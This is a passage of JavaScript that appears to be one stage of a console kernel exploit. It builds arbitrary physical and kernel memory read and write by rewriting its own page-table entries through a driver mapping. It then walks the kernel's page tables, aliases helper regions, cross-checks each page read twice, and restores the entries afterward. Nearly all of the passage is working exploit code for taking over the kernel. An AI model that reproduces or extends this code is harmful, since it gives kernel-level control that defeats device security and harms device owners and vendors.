                        seen = copyRepeat(at & ~0xfffn, r.a[0], false);
                        if (seen.foreign) {
                            readStats.samePages += 1;
                            readTold();
                        }
                    }
                    out.set(r.a[0].subarray(off, off + n), done);
                    done += n;
                }
                return out;
            };

            writePhys = async function (pa, data) {
                var done = 0, n, w, at, vaF, rd, i2, looks, same, bad;
                while (done < data.length) {
                    at = pa + BigInt(done);
                    if (!ramOK(at & ~0xfffn)) throw new Error("krw-phys-outside-" + hex64(at));
                    n = Math.min(data.length - done, 0x1000 - Number(at & 0xfffn));
                    vaF = await mapF(at & ~0xfffn, RW);
                    w = await wUser(vaF + (at & 0xfffn), data.slice(done, done + n));
                    if (!w.ok) throw new Error("krw-phys-write-" + w.why);
                    /* What was written must be there. The copy read back may
                     * be another page's bytes (on the console a copy now and
                     * then is), so one look that does not show what was
                     * written decides nothing: the page is looked at again
                     * through the entry it was written with, three looks at
                     * most. Nothing is written again (a second write would be
                     * a new decision). A look that shows what was written
                     * ends it; when none does, the write is not known to be
                     * there, and the run ends as it ended before this. */
                    for (looks = 1, same = false, bad = null; ; looks += 1) {
                        rd = await rUser(vaF + (at & 0xfffn), n);
                        if (!rd.ok) throw new Error("krw-phys-reread-" + rd.why);
                        same = true;
                        for (i2 = 0; i2 < n; i2 += 1)
                            if (rd.bytes[i2] !== data[done + i2]) { same = false; break; }
                        if (same || looks === 3) break;
                        if (bad === null) bad = rd.bytes;
                    }
                    if (looks > 1)
                        /* said of: a read-back that did not show what was written, how many
                         * looks it took, and what the last look showed (null: not it either) */
                        await tellStale({kind: "read-back", pageHex: hex64(at & ~0xfffn), looks: looks,
                            was: headHex(bad), now: same ? headHex(rd.bytes) : null});
                    if (!same) throw new Error("krw-phys-write-not-taken");
                    done += n;
                    await slotStill();
                    /* the copy of what was written is the last page this way
                     * read (a whole one), kept as such; and what the page holds
                     * is kept as the page's own */
                    if (n === 0x1000 && (at & 0xfffn) === 0n) {
                        copyKeep(0, at & ~0xfffn, rd.bytes);
                        ownKeep(at & ~0xfffn, rd.bytes);
                    }
                }
            };
            /* a kernel address: the kernel's map of memory is the address
             * itself minus the map's start; anything else is followed through
             * the tables (large pages included); what the tables do not lead
             * to in the kernel's image is reached through where the image
             * lies in memory (one piece) */
            /* The tables below the top level of the kernel's half do not
             * change from here on (no driver write is made any more): each
             * is read once and kept; a page of it that has no entry where
             * one is looked for is read again before the address is given
             * up. */
            var kc2 = {};
            kvaPa = async function (kva) {
                if (kva >= m1 && kva - m1 < 0x1000000000n) return kva - m1;
                var t = pml4Phys, e, lev, tab, key, idx;
                for (lev = 0; lev < 4; lev += 1) {
                    idx = Number((kva >> BigInt(39 - 9 * lev)) & 0x1ffn);
                    if (lev === 0) e = u64(pml4Bytes, idx * 8);
                    else {
                        key = hex64(t);
                        tab = lev === 1 ? kcache[key] : kc2[key];
                        if (!tab) tab = await readPhys(t, 0x1000);
                        e = u64(tab, idx * 8);
                        if (!(e & 1n) && lev > 1 && !(tab === kc2[key])) {
                            tab = await readPhys(t, 0x1000);
                            e = u64(tab, idx * 8);
                        }
                        if (lev === 1) kcache[key] = tab; else kc2[key] = tab;
                    }
                    if (!(e & 1n) && lev === 3 && tab === kc2[key]) {
                        /* the table page was kept from an earlier read: the
                         * kernel may have mapped something there since */
                        tab = await readPhys(t, 0x1000);
                        kc2[key] = tab;
                        e = u64(tab, idx * 8);
                    }
                    if (!(e & 1n)) {
                        if (kernphys > 0n && kva >= link) return kernphys + (kva - link);
                        throw new Error("krw-kva-unmapped-" + hex64(kva));
                    }
                    if (lev === 3) return (e & ENTRY_MASK) + (kva & 0xfffn);
                    /* a large page: only the address bits of the entry count.
                     * On a console of another model (a fat, 29 November 2026)
                     * the kernel maps part of its image as 2 MiB pages whose
                     * entry carries the no-execute bit; with that bit left in
                     * the address the read of the root directory was refused */
                    if (e & LARGE)
                        return lev === 2 ? (e & ENTRY_MASK & ~0x1fffffn) + (kva & 0x1fffffn) :
                            (e & ENTRY_MASK & ~0x3fffffffn) + (kva & 0x3fffffffn);
                    if (!paOK(e & ENTRY_MASK)) {
                        throw new Error("krw-kva-table-outside-" + hex64(e));
                    }
                    t = e & ENTRY_MASK;
                }
                throw new Error("krw-kva-unmapped-" + hex64(kva));
            };
            /* from here on the node of a write is taken off the object's list
             * by hand as soon as the write has returned */
            linkMode = "restore";
            function sameBytes(a2, b2) {
                if (a2.length !== b2.length) return false;
                for (var i3 = 0; i3 < a2.length; i3 += 1) if (a2[i3] !== b2[i3]) return false;
                return true;
            }
            function headHex(b2) {
                var h2 = "", j2;
                for (j2 = 0; j2 < 64 && j2 < b2.length; j2 += 1) h2 += ("0" + b2[j2].toString(16)).slice(-2);
                return h2;
            }
            /* ---- what a copy may answer with, and when it is not believed ----
             * On the console a copy now and then answers with the bytes of
             * another page (seen on the console as "the page read before"; in the
             * rows of logged sessions  the odd copy is always a whole other
             * page, never a partly wrong one). The two ways of one read
             * catch that as long as one of them is answered right. They do
             * not catch it when both are answered with the page each read
             * before: both ways read the same pages in the same order, so
             * they answer alike, and the comparison believes them. (One    
             * session fits this: the first table page read both ways after
             * bookkeeping was read came back as a page with about 470
             * entries the bookkeeping does not list, was written into the
             * table page, and the audit refused the repair; my inference
             * from the rows, not a proof.)
             * So the last few copies each way believed are kept, with the
             * page they were read for. A copy that repeats one of them byte
             * for byte for another page is not believed. It is read again
             * through entries never used; a copy that was not believed is
             * not kept, so the same answer again is caught again. When the
             * same bytes come back once more, two other pages are read and
             * believed in between first: a copy that answers with the page
             * read before then gives one of those, so the same bytes after
             * that are the page's own (two pages lie in between, so the copy
             * before last is covered as well). A read that keeps coming back
             * with what is not its own ends as an unstable read ends: the
             * run stops before anything is written.
             * A copy that repeats another page's bytes because the two pages
             * hold the same bytes costs nothing wrong: the answer is right;
             * it costs the reads made to find that out (counted, not said
             * of). One kind of copy is not held to the check: a page of
             * nothing but zeros asked for whole both ways (the leaf step
             * reads the kernel's image page by page, and one empty page
             * after the other would be read three times over for nothing).
             * An empty page believed for another costs there what it cost
             * before there was a check: a leaf not found ends the leaf step
             * without a write. From here on nothing is read one way: every
             * page is read both ways (readPhys, kread2 and tableRead all go
             * through readBoth), because one way cannot tell a wrong copy
             * that does not repeat a kept copy, and the pages read decide
             * things (the bookkeeping's among them: a mapping they seem not
             * to list would end the repair). */
            var COPY_KEEP = 4, copySeen = [[null, null, null, null], [null, null, null, null]], copyAt = [0, 0];
            /* what the reads say of themselves, from the first read of these entries on: the
             * repair's report (made later) is given these numbers by readTold, so that a read
             * made before the report exists is counted and described in it as well */
            var readStats = {stalePairs: 0, readBack: 0, samePages: 0, staleRows: [], pairs: 0,
                disagree: 0, misses: 0, recovered: 0, unstable: 0};
            /* the first disagreements of the reads both ways, kept for the log: one array from
             * the first read on, given to the repair's report as it is (the first eight) */
            var oddReads = [];
            /* What the stage itself wrote into a page and read back there (a
             * whole page): kept by page, apart from the copies kept by way.
             * The audit reads each table page again long after it was written;
             * however many pages were read in between, a copy of a page with
             * those bytes is the page's own (where two table pages hold the
             * same bytes, that must not pass for the page read before). A copy
             * of the page with other bytes is judged as any other copy. */
            var OWN_KEEP = 512, ownSeen = new Map();
            function ownKeep(pa, bytes) {
                if (ownSeen.has(pa)) ownSeen.delete(pa);
                ownSeen.set(pa, {pa: pa, bytes: bytes});
                if (ownSeen.size > OWN_KEEP) ownSeen.delete(ownSeen.keys().next().value);
            }
            function copySame(e, bytes) {
                var b = e.bytes;
                if (b[0] !== bytes[0] || b[1024] !== bytes[1024] || b[2048] !== bytes[2048] ||
                        b[3072] !== bytes[3072] || b[4095] !== bytes[4095]) return false;
                return sameBytes(b, bytes);
            }
            function zeroBytes(bytes) {
                for (var i = 0; i < 0x1000; i += 4)
                    if (bytes[i] | bytes[i + 1] | bytes[i + 2] | bytes[i + 3]) return false;
                return true;
            }
            /* Do these bytes repeat, byte for byte, a copy kept for another
             * page? And were they kept for this page (then they are known to
             * be its own)? */
            function copyRepeat(pa, bytes, zeroOk) {
                var out = {foreign: false, own: false, ofPa: 0n, way: -1}, w, i, e;
                if (bytes.length !== 0x1000 || (zeroOk && zeroBytes(bytes))) return out;
                if (ownSeen.has(pa) && copySame(ownSeen.get(pa), bytes)) {
                    out.own = true;
                    return out;
                }
                for (w = 0; w < 2; w += 1)
                    for (i = 0; i < COPY_KEEP; i += 1) {
                        e = copySeen[w][i];
                        if (e === null || !copySame(e, bytes)) continue;
                        if (e.pa === pa) out.own = true;
                        else if (!out.foreign) { out.foreign = true; out.ofPa = e.pa; out.way = w; }
                    }
                return out;
            }
            function copyKeep(way, pa, bytes) {
                copySeen[way][copyAt[way]] = {pa: pa, bytes: bytes};
                copyAt[way] = (copyAt[way] + 1) % COPY_KEEP;
            }
            /* A copy not believed is said of once the read is settled (the
             * copy read instead of it gave other bytes: it was another
             * page's; or the read never settled): counted, kept for the
             * result (the first eight) and printed as a row (the first
             * four). The read-back of a write that did not show what was
             * written is said of the same way (readBack). Two pages that
             * hold the same bytes are not said of: they are counted only
             * (samePages). */
            async function tellStale(row) {
                row = Object.freeze(row);
                if (row.kind === "read-back") readStats.readBack += 1;
                else readStats.stalePairs += 1;
                if (readStats.staleRows.length < 8) readStats.staleRows.push(row);
                readTold();
                if (readStats.staleRows.indexOf(row) < 4) await emit("STALE-READ", row);
            }
            /* the counters of the reads in the repair's report (from where it exists) */
            function readTold() {
                if (typeof rep !== "object" || rep === null) return;
                rep.stalePairs = readStats.stalePairs;
                rep.samePages = readStats.samePages;
                rep.staleReads = readStats.staleRows;
                if (readStats.readBack) rep.readBack = readStats.readBack;
                if (readStats.disagree) rep.disagree = readStats.disagree;
                if (readStats.misses) rep.consensusMisses = readStats.misses;
                if (readStats.recovered) rep.recoveredReads = readStats.recovered;
                if (readStats.unstable) rep.unstable = readStats.unstable;
            }
            /* two entries of the list that lie next to each other in our page:
             * the first one place above the second (the list runs downwards) */
            function beside(a, b) {
                return (a >> 9) === (b >> 9) && (a & 511) === (b & 511) + 1;
            }
            /* The entries e[from..to) of our page looked at through the
             * driver's entry (what lies next to each other in one copy):
             * those that no longer hold what was put there, with what they
             * hold now. */
            async function entriesLook(e, want, from, to) {
                var out = [], i, j, k, rd, at;
                for (i = from; i < to; i = j) {
                    for (j = i + 1; j < to && beside(e[j - 1], e[j]); j += 1) {}
                    rd = await rUser(vP + BigInt(e[j - 1] & 511) * 8n, (j - i) * 8);
                    if (!rd.ok) throw new Error("krw-entry-look-" + rd.why);
                    for (k = i; k < j; k += 1) {
                        at = ((e[k] & 511) - (e[j - 1] & 511)) * 8;
                        if (u64(rd.bytes, at) !== want[k]) out.push({k: k, now: u64(rd.bytes, at)});
                    }
                }
                return out;
            }
            /* the kernel wrote into these entries of our page: each page of
             * 16 KiB it wrote is counted once */
            function entriesTook(e, want, bad) {
                var seen = {}, i, key;
                for (i = 0; i < bad.length; i += 1) {
                    key = hex64((BigInt(e[bad[i].k] >> 9) << 40n) | BigInt((e[bad[i].k] & 511) >> 2));
                    kernelTook(e[bad[i].k], want[bad[i].k], bad[i].now, seen[key] === 1);
                    seen[key] = 1;
                }
            }
            /* The same pages copied twice, each copy through an entry never
             * used before. The entries (two per page) are written in one
             * copy where they lie next to each other in our page, and
             * looked at once before anything goes through them (as each
             * entry was looked at after it was written before: an entry
             * that a wrong copy left holding another address would be gone
             * through before a look after could see it, and would give
             * whatever lies at that address). After the first way's copies
             * the entries gone through are looked at once more, after the
             * second way's once more: the kernel wrote nothing into them
             * meanwhile. So a page read both ways costs five copies through
             * the pipe and one look at its two entries where the two ways
             * made one at a time cost eight. Returns the copies of each
             * way, one per page. */
            async function readPair(pages, secondFirst, restarts) {
                var n = pages.length, e = [], want = [], order = [], i, j, k, data, w, a = [], b = [], rd, bad;
                for (i = 0; i < n; i += 1) {
                    if (!ramOK(pages[i])) throw new Error("krw-phys-outside-" + hex64(pages[i]));
                    a.push(null);
                    b.push(null);
                    order.push(secondFirst ? n + i : i);
                }
                for (i = 0; i < n; i += 1) order.push(secondFirst ? i : n + i);
                for (i = 0; i < 2 * n; i += 1) {
                    k = takeEntry();
                    if (k < 0) throw new Error("krw-access-used-up-" + freshList.length);
                    e.push(k);
                    want.push(pages[i < n ? i : i - n] | RO);
                }
                /* written: what lies next to each other in the page in one copy */
                for (i = 0; i < e.length; i = j) {
                    for (j = i + 1; j < e.length && beside(e[j - 1], e[j]); j += 1) {}
                    data = new Uint8Array((j - i) * 8);
                    for (k = i; k < j; k += 1) data.set(leBytes(want[k]), ((e[k] & 511) - (e[j - 1] & 511)) * 8);
                    w = await wUser(vP + BigInt(e[j - 1] & 511) * 8n, data);
                    if (!w.ok) throw new Error("krw-entry-write-" + w.why);
                }
                /* looked at before anything goes through them, as each entry was looked at
                 * after it was written before: an entry that does not hold what
                 * was written into it was written by the kernel, and gone through it would
                 * give whatever lies at the address it holds now. Such a page of our own is
                 * the kernel's from then on; the pair is read again through other entries
                 * (at most three times), then the run ends as it did on a lost entry. */
                bad = await entriesLook(e, want, 0, 2 * n);
                if (bad.length !== 0) {
                    entriesTook(e, want, bad);
                    if (restarts >= 3) throw new Error("krw-entry-lost-" + hex64(bad[0].now));
                    return await readPair(pages, secondFirst, restarts + 1);
                }
                lastMap = null;
                for (i = 0; i < 2 * n; i += 1) {
                    if (i === n) {
                        /* the entries gone through so far: the kernel wrote nothing into them meanwhile */
                        bad = await entriesLook(e, want, order[0], order[n - 1] + 1);
                        if (bad.length !== 0) {
                            entriesTook(e, want, bad);
                            /* the entries not gone through yet may lie in a page the kernel
                             * mapped: the pages are read again through other entries */
                            if (restarts < 3) return await readPair(pages, secondFirst, restarts + 1);
                        }
                    }
                    rd = await rUser(slotVa(e[order[i]]), 0x1000);
                    if (!rd.ok) {
                        /* an entry is gone: the kernel mapped the page of 16 KiB it lies in */
                        bad = await entriesLook(e, want, 0, 2 * n);
                        entriesTook(e, want, bad);
                        if (bad.length === 0 || restarts >= 3) throw new Error("krw-phys-read-" + rd.why);
                        return await readPair(pages, secondFirst, restarts + 1);
                    }
                    if (order[i] < n) a[order[i]] = rd.bytes;
                    else b[order[i] - n] = rd.bytes;
                }
                /* looked at again: the kernel wrote nothing into these entries meanwhile */
                bad = await entriesLook(e, want, 0, 2 * n);
                if (bad.length !== 0) entriesTook(e, want, bad);
                accessChecks += 2 * n;
                readStats.pairs += 1;
                return {a: a, b: b, slots: e};
            }
            /* Two other pages (the page above our own in the tables, and our
             * own page itself) read and believed, so that a copy which
             * answers with the page read before gives one of those from now
             * on. False when one of them did not come back as one answer. */
            async function pairBarrier() {
                var others = [pdPa, hPa], i, r, sA, sB, page;
                for (i = 0; i < others.length; i += 1) {
                    page = others[i] & ~0xfffn;
                    if (!ramOK(page)) continue;
                    r = await readPair([page], false, 0);
                    if (!sameBytes(r.a[0], r.b[0])) return false;
                    sA = copyRepeat(page, r.a[0], false);
                    sB = copyRepeat(page, r.b[0], false);
                    if ((sA.foreign && !sA.own) || (sB.foreign && !sB.own)) return false;
                    copyKeep(0, page, r.a[0]);
                    copyKeep(1, page, r.b[0]);
                }
                return true;
            }
            /* each way once more, after the two disagreed: a pair of its own
             * (a function of its own: what is read again is told from what is
             * read first, on a call stack) */
            async function readPairMore(pages, secondFirst) {
                return await readPair(pages, secondFirst, 0);
            }
            /* the pieces of one read through the kernel's tables: the page
             * each lies in, and where in it */
            async function piecesOf(kva, count) {
                var out = [], done = 0, pa, off, n;
                while (done < count) {
                    pa = await kvaPa(kva + BigInt(done));
                    off = Number(pa & 0xfffn);
                    n = Math.min(count - done, 0x1000 - off);
                    out.push({pa: pa & ~0xfffn, off: off, n: n});
                    done += n;
                }
                return out;
            }
            function piecesAgree(pieces, x, y) {
                var i, a, b, k, e;
                for (i = 0; i < pieces.length; i += 1) {
                    a = x[i];
                    b = y[i];
                    e = pieces[i].off + pieces[i].n;
                    for (k = pieces[i].off; k < e; k += 1) if (a[k] !== b[k]) return false;
                }
                return true;
            }
            function piecesBytes(pieces, x) {
                var out = new Uint8Array(pieces.reduce(function (s, p) { return s + p.n; }, 0)), done = 0, i;
                for (i = 0; i < pieces.length; i += 1) {
                    out.set(x[i].subarray(pieces[i].off, pieces[i].off + pieces[i].n), done);
                    done += pieces[i].n;
                }
                return out;
            }
            /* the two copies believed repeat the page one of them answered for another address? */
            function copiesRepeat(pieces, x, y, zeroOk) {
                var i, sA, sB;
                for (i = 0; i < pieces.length; i += 1) {
                    sA = copyRepeat(pieces[i].pa, x[i], zeroOk);
                    sB = copyRepeat(pieces[i].pa, y[i], zeroOk);
                    if ((sA.foreign || sB.foreign) && !sA.own && !sB.own)
                        return {i: i, ofHex: hex64(sA.foreign ? sA.ofPa : sB.ofPa), way: sA.foreign ? sA.way : sB.way};
                }
                return null;
            }
            function copiesSame(x, y) {
                for (var i = 0; i < x.length; i += 1) if (!sameBytes(x[i], y[i])) return false;
                return true;
            }
            /* A read both ways until the two agree, and what they agree on is
             * not a page one of them answered for another address shortly
             * before. Every read that decides something is made this way.
             * When the two differ, both are made again and an answer is
             * accepted only when it appears through both paths: a match seen
             * twice through one path alone is not enough. A short burst can
             * make all four answers different on the console, so the complete
             * four-read check is retried, bounded, before the read is called
             * unstable. Equality always means every byte of two full results;
             * there is no majority or structural guess. The first
             * disagreements are kept for the log. Returns {a, b, same}: the
             * copies each way believed, one per page, and whether the read
             * was believed as two pages with one content (counted in
             * samePages here, so that the caller does not count it again). */
            async function readBoth(pieces, atHex, count, logOdd, secondFirst, zeroOk) {
                var pas = [], r, r2, tried, round, differed = false, flagged = null, barrier = false, logged = false, i,
                    keep, verdict, which, sameAgain;
                if (pieces.length === 0) return {a: [], b: [], same: false};
                for (i = 0; i < pieces.length; i += 1) pas.push(pieces[i].pa);
                for (round = 0; round < 8; round += 1) {
                    r = await readPair(pas, false, 0);
                    if (piecesAgree(pieces, r.a, r.b)) tried = [[r.a, r.b, "first"]];
                    else {
                        if (!differed) {
                            readStats.disagree += 1;
                            readTold();
                            differed = true;
                        }
                        /* each way once more */
                        r2 = await readPairMore(pas, secondFirst);
                        tried = [];
                        if (piecesAgree(pieces, r.a, r2.b)) tried = [[r.a, r2.b, "first"]];
                        else if (piecesAgree(pieces, r.b, r2.a)) tried = [[r.b, r2.a, "second"]];
                        else if (piecesAgree(pieces, r2.a, r2.b)) tried = [[r2.a, r2.b, "third"]];
                        which = tried.length === 1 ? tried[0][2] : "neither";
                        if (!logged) {
                            /* the first disagreements, kept for the log: one array from the
                             * first read on, so that a read made after the repair's report was
                             * filled is described in it as well (it is counted there) */
                            if (logOdd && oddReads.length < 8)
                                oddReads.push(Object.freeze({atHex: atHex, bytes: count, which: which,
                                    round: round + 1, first: headHex(piecesBytes(pieces, r.a)),
                                    second: headHex(piecesBytes(pieces, r.b)), third: headHex(piecesBytes(pieces, r2.b)),
                                    fourth: headHex(piecesBytes(pieces, r2.a))}));
                            logged = true;
                        }
                    }
                    if (tried.length === 1) {
                        keep = tried[0];
                        verdict = copiesRepeat(pieces, keep[0], keep[1], zeroOk);
                        sameAgain = flagged !== null && copiesSame(flagged.a, keep[0]) && copiesSame(flagged.b, keep[1]);
                        if (verdict === null || (sameAgain && barrier)) {
                            /* believed: no other page's bytes; or the same bytes once more after two
                             * other pages were read in between (then they are this page's own) */
                            if (flagged === null) readTold();
                            else if (sameAgain) {
                                /* two pages with one content (or a content met before): counted only */
                                readStats.samePages += 1;
                                readTold();
                            } else
                                await tellStale({kind: "both-ways", atHex: atHex, bytes: count, round: round + 1,
                                    pageHex: hex64(flagged.page), ofHex: flagged.ofHex, way: flagged.way, slots: flagged.slots,
                                    was: flagged.was, now: headHex(piecesBytes(pieces, keep[0]))});
                            /* a recovery is a read whose ways disagreed, or whose copy was
                             * answered with another page; two pages with one content are not */
                            if (differed || (flagged !== null && !sameAgain)) {
                                readStats.recovered += 1;
                                readTold();
                            }
                            for (i = 0; i < pas.length; i += 1) {
                                copyKeep(0, pas[i], keep[0][i]);
                                copyKeep(1, pas[i], keep[1][i]);
                            }
                            return {a: keep[0], b: keep[1], same: sameAgain};
                        }
                        if (!sameAgain) {
                            /* another page's bytes: not believed, and not kept as this page's. A copy
                             * not believed before this round that gives other bytes now was the
                             * other page's indeed: said of. */
                            if (flagged !== null)
                                await tellStale({kind: "both-ways", atHex: atHex, bytes: count, round: round + 1,
                                    pageHex: hex64(flagged.page), ofHex: flagged.ofHex, way: flagged.way, slots: flagged.slots,
                                    was: flagged.was, now: headHex(piecesBytes(pieces, keep[0]))});
                            flagged = {a: keep[0], b: keep[1], page: pas[verdict.i], ofHex: verdict.ofHex, way: verdict.way,
                                slots: Object.freeze(r.slots.slice(0, 2 * pas.length).map(hex64)), was: headHex(piecesBytes(pieces, keep[0]))};
                            barrier = false;
                        }
                        if (round === 7) {
                            await tellStale({kind: "both-ways-unstable", atHex: atHex, bytes: count, round: round + 1,
                                pageHex: hex64(flagged.page), ofHex: flagged.ofHex, way: flagged.way, slots: flagged.slots,
                                was: flagged.was, now: null});
                            break;
                        }
                        /* read again through other entries. The same bytes once more: two other pages
                         * are read and believed in between before they are believed (once) */
                        if (sameAgain && !barrier) barrier = await pairBarrier();
                        continue;
                    }
                    readStats.misses += 1;
                    readTold();
                    flagged = null;
                    barrier = false;
                }
                readStats.unstable += 1;
                readTold();
                throw new Error("krw-read-unstable-" + atHex);
            }
            pml4Bytes = await readPhys(pml4Phys, 0x1000);
            /* the table page that holds the entry through which our own page
             * is mapped (through our own tables) */
            tabCache = {};
            accessPa = await ptPaOf(accessPage);
            /* Our own page's entries are taken out by this, ours last, and
             * it is in place from now on for any end of the run (the repair
             * may stop in the middle): the two entries that put our page
             * under the other parts of the region go first, through an
             * entry of the first part that was kept for this. The page maps
             * itself through one entry, and through another it reaches the
             * table page that holds the entry through which it is mapped;
             * so every other entry goes through itself, then the entry that
             * leads to that table page is cleared, through it the driver's
             * entry, and the last two through itself. */
            var tablesClosed = false;
            closeTables = async function () {
                if (tablesClosed) return 1;
                var z8 = new Uint8Array(8), wz, rz, a3;
                if (aliasN > 1) {
                    var vaT2 = await mapS(reserved[0], pdPa, RW);
                    for (a3 = 1; a3 < aliasN; a3 += 1) {
                        wz = await wUser(vaT2 + BigInt(a3) * 8n, z8);
                        if (!wz.ok) throw new Error("krw-alias-restore-" + a3 + "-" + wz.why);
                        rz = await rUser(vaT2 + BigInt(a3) * 8n, 8);
                        if (!rz.ok || u64(rz.bytes, 0) !== 0n)
                            throw new Error("krw-alias-restore-" + a3 + "-" + (rz.ok ? hex64(u64(rz.bytes, 0)) : rz.why));
                    }
                }
                var sSelf = reserved[1];
                var vaS = await mapS(sSelf, hPa, RW), vaX = await mapS(reserved[2], accessPa, RW);
                /* every entry above the page's own mapping, whichever list it is on,
                 * except the two that are still needed and the pages of the helper
                 * region that are the kernel's (their mappings stay) */
                for (i = 32; i < 512; i += 1) {
                    if (i === sSelf || i === reserved[2]) continue;
                    if (kernelKept[i >> 2]) continue;
                    wz = await wUser(vaS + BigInt(i) * 8n, z8);
                    if (!wz.ok) throw new Error("krw-own-entry-" + wz.why);
                }
                /* a page of the helper region that is the kernel's and holds one
                 * of our own entries: the kernel's mapping goes back where ours
                 * was (ours last: the entry through which this page is reached
                 * goes without one) */
                var k4, kq;
                for (k4 = 0; k4 < 128; k4 += 1) {
                    if (!kernelKept[k4] || !(k4 * 4 <= sSelf && sSelf < k4 * 4 + 4)) continue;
                    for (kq = 0; kq < 4; kq += 1) {
                        if (k4 * 4 + kq === sSelf) continue;
                        wz = await wUser(vaS + BigInt(k4 * 4 + kq) * 8n, kernelKept[k4].subarray(kq * 8, kq * 8 + 8));
                        if (!wz.ok) throw new Error("krw-kernel-page-write-" + wz.why);
                    }
                }
                /* the driver's entry, through the table page it lies in */
                wz = await wUser(vaX + BigInt(accessSlot) * 8n, z8);
                if (!wz.ok) throw new Error("krw-access-entry-" + wz.why);
                wz = await wUser(vaS + BigInt(reserved[2]) * 8n, z8);
                if (!wz.ok) throw new Error("krw-own-last-entry-" + wz.why);
                wz = await wUser(vaS + BigInt(sSelf) * 8n, z8);
                if (!wz.ok) throw new Error("krw-self-entry-" + wz.why);
                /* what the processor may still hold of these addresses */
                tlbFlush();
                vP = 0n;
                tablesClosed = true;
                return 1;
            };
            var pSlow = dmCache.get(pml4Phys), pAgree = pSlow !== undefined && sameBytes(pSlow, pml4Bytes);
            await emit("ACCESS", Object.freeze({through: "own-page", slots: slots.length, sameAsSlowRead: pAgree ? 1 : 0,
                helperTableHex: hex64(hPa), accessTableHex: hex64(accessPage), accessSlot: accessSlot}));
            if (!pAgree) throw new Error("krw-access-mismatch");
            /* the top-level table and the two tables on the way to the helper
             * region, read whole before: read again they must be the same */
            var slowPages = Array.from(dmCache.keys()).slice(0, 3), reOk = 0, reBad = null;
            for (i = 0; i < slowPages.length; i += 1) {
                var bA = await readPhys(slowPages[i], 0x1000), bS = dmCache.get(slowPages[i]);
                if (sameBytes(bA, bS)) reOk += 1;
                else if (reBad === null)
                    reBad = Object.freeze({pageHex: hex64(slowPages[i]), slow: headHex(bS), again: headHex(bA)});
            }
            extra.accessAgain = Object.freeze({ok: reOk, of: slowPages.length, bad: reBad});
            await emit("ACCESS2", extra.accessAgain);
            if (reOk !== slowPages.length || slowPages.length !== 3)
                throw new Error("krw-access-again-" + reOk + "-" + slowPages.length);
            /* The page under the other parts of the region. It is made sure
             * first that the page reached is the helper region's own: its
             * first entry names the table page (read through two entries,
             * one and the same), else the tables are walked again; nothing
             * is written into a page that is not known to be this one.
             * Then the entries above the first, empty as they must be in a
             * region of which only the first page is touched; each is
             * written, read back, and checked by use: the top-level table
             * read through that part must be what it is through the first.
             * A part that fails is put back to empty, and no part from it on
             * is used. */
            var vaT = await mapF(pdPa, RW), pd0 = [], wT, rdT, hp, pdOk = false, tryT, eT, vaTb, rdTb, eTb,
                vH, rH, rH0, okH, tH, z8T = new Uint8Array(8), aliasBad = 0;
            for (tryT = 0; tryT < 5 && !pdOk; tryT += 1) {
                rdT = await rUser(vaT, 8);
                eT = rdT.ok ? u64(rdT.bytes, 0) : 0n;
                vaTb = await mapF(pdPa, RW);
                rdTb = await rUser(vaTb, 8);
                eTb = rdTb.ok ? u64(rdTb.bytes, 0) : 1n;
                pdOk = (eT & 1n) === 1n && (eT & ENTRY_MASK) === hPa && eT === eTb;
                if (pdOk) break;
                vaT = vaTb;
                if ((await walkK(hVa)) < 0n || lastPt !== hPa || lastPd === 0n) throw new Error("krw-alias-walk");
                if (lastPd !== pdPa) { pdPa = lastPd; vaT = await mapF(pdPa, RW); }
            }
            extra.accessPage = Object.freeze({ok: pdOk ? 1 : 0, firstHex: hex64(eT), pageHex: hex64(pdPa)});
            if (!pdOk) throw new Error("krw-alias-page-" + hex64(pdPa) + "-" + hex64(eT));
            for (hp = 1; hp < HPARTS; hp += 1) {
                rdT = await rUser(vaT + BigInt(hp) * 8n, 8);
                pd0.push(rdT.ok ? u64(rdT.bytes, 0) : 1n);
            }
            /* under as many parts in a row as are empty, from the second */
            aliasN = 1;
            for (hp = 1; hp < HPARTS && pd0[hp - 1] === 0n; hp += 1) aliasN = hp + 1;
            for (hp = 1; hp < aliasN; hp += 1) {
                wT = await wUser(vaT + BigInt(hp) * 8n, leBytes(hPa | RW));
                rdT = wT.ok ? await rUser(vaT + BigInt(hp) * 8n, 8) : {ok: false};
                if (!wT.ok || !rdT.ok || u64(rdT.bytes, 0) !== (hPa | RW))
                    throw new Error("krw-alias-entry-" + hp);
            }
            /* Every address read through above (the top-level table through
             * the entry of each part) was used with the entry pointing at
             * that table: the entry of those places is never re-pointed (the
             * processor may keep the translation it has used). So these
             * entries of the other parts are left out of the list: an entry
             * of the first part is used there only, and of every other part
             * only when it was never read through. */
            var aliasSeen = {}, aliasLeft = 0;
            for (hp = 1; hp < aliasN; hp += 1) {
                /* by use: the top-level table through that part, and through the first: one and the same */
                okH = false;
                for (tH = 0; tH < 2 && !okH; tH += 1) {
                    vH = await mapF(pml4Phys, RO);
                    aliasSeen[lastTaken & 511] = 1;
                    rH0 = await rUser(vH, 0x1000);
                    rH = await rUser(vH + BigInt(hp) * 0x200000n, 0x1000);
                    okH = rH0.ok && rH.ok && sameBytes(rH0.bytes, rH.bytes);
                    /* these copies are pages each way read (kept as such for the check above) */
                    if (rH0.ok && rH0.bytes.length === 0x1000) copyKeep(0, pml4Phys, rH0.bytes);
                    if (rH.ok && rH.bytes.length === 0x1000) copyKeep(1, pml4Phys, rH.bytes);
                }
                if (okH) continue;
                wT = await wUser(vaT + BigInt(hp) * 8n, z8T);
                rdT = wT.ok ? await rUser(vaT + BigInt(hp) * 8n, 8) : {ok: false};
                if (!wT.ok || !rdT.ok || u64(rdT.bytes, 0) !== 0n) throw new Error("krw-alias-back-" + hp);
                aliasBad = hp;
                aliasN = hp;
                break;
            }
            for (fa = 1; fa < aliasN; fa += 1)
                for (fl = 0; fl < slots.length; fl += 1)
                    if (!aliasSeen[slots[fl]]) freshList.push(fa * 512 + slots[fl]);
                    else aliasLeft += 1;
            extra.accessFresh = Object.freeze({parts: aliasN, addresses: freshList.length - nextF,
                page: extra.accessPage, notBefore: aliasBad, notReused: aliasLeft});
            extra.aliasNotBefore = aliasBad;
            await emit("ALIAS", extra.accessFresh);

            /* ---- window: the helper region reached directly ----
             * Not in this release: on the console the views
             * failed their own check, and the copies through the pipe did
             * not work after it. The code that made them is gone. What stays:
             * the WINDOW2 row (always `why: "off"`), the two doors of wUser
             * and rUser above, and window2End, which the run's close calls
             * and which has nothing to give back. */
            var v2SavedC = null, v2SavedD = null;
            /* the views are the program's own again (or, with nothing to
             * put them back with, are let go of: not used, and collected) */
            async function window2End() {
                var info = v2, c = 0, d = 0;
